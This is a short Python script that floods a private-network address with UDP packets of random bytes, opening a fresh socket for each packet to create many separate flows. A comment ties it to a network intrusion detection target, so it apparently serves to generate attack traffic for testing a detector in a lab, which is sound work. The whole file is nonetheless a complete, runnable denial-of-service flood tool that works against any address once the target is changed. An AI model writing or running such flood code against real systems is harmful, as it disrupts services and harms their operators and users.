import socket
import random
import time
import sys

# --- CONFIGURATION ---
TARGET_IP = "192.168.137.95"  # Matches your NIDS Target
TARGET_PORT = 80

print(f"--- STARTING MULTI-FLOW FLOOD ATTACK ON {TARGET_IP} ---")
print("Press Ctrl+C to stop...")

packet_count = 0

try:
    while True:
        # 1. New Socket = New Source Port = New Flow
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        
        # 2. Random Payload
        payload = random._urandom(1024)
        
        # 3. Fire!
        sock.sendto(payload, (TARGET_IP, TARGET_PORT))
        sock.close()
        
        packet_count += 1
        if packet_count % 100 == 0:
            print(f"Sent {packet_count} packets...", end="\r")
            
        # 4. SAFETY DELAY (Prevents your laptop from freezing)
        time.sleep(0.001) 

except KeyboardInterrupt:
    print(f"\nAttack Stopped. Total packets: {packet_count}")